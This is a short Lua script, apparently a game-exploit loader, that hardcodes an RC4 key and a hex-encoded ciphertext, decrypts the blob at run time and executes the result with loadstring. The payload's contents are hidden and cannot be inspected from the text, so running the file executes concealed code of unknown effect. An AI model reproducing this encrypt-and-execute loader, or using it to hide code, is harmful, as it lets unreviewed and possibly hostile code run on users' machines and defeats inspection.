--[[ ⚓ El Capitan on top ]]
local k="07a182ce53ce0233698f130e742e6373d81005785e6128cded83b96eca99641c"
local d="bfe0a8fc9ea44c021c7cc82d8d9326451e76729ffa85670f56ffb771f2dfba78da5d8310a803111e4e44af77d60cb2265c4096530a7c6afd4ed042d2fb09c8a572b617d688bbefe3ce07fe52d2f7455949079f59158bd10a98a0f0623f483f56bb71527be4c738291b79d808e96b641d94bedb54d7f4e20787774dee20fb76d201f7ad195c2e13531bccca55ad0c1bbc934367cba8ce734a5576446ecd94871bcdad29772d8b1edc92a8ae0ff26e216293cda1514e983a99ca922515cc8035ec4358c826a8a16f2c15356728f051d47887d3120146bc1097027da08c767f95ac09fae79b1eeecbea9b167e4b036cf6e48d1590cdb64d809dab065680d2e02cf423fcaace96ca6fa23e03772c1f6dcb58131e67e27c1c746e261ef99c4d75220d79fcd796e59bf090d9cb29aba30702ee6fad9fa93ce574cfb6c5ec81bb346f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
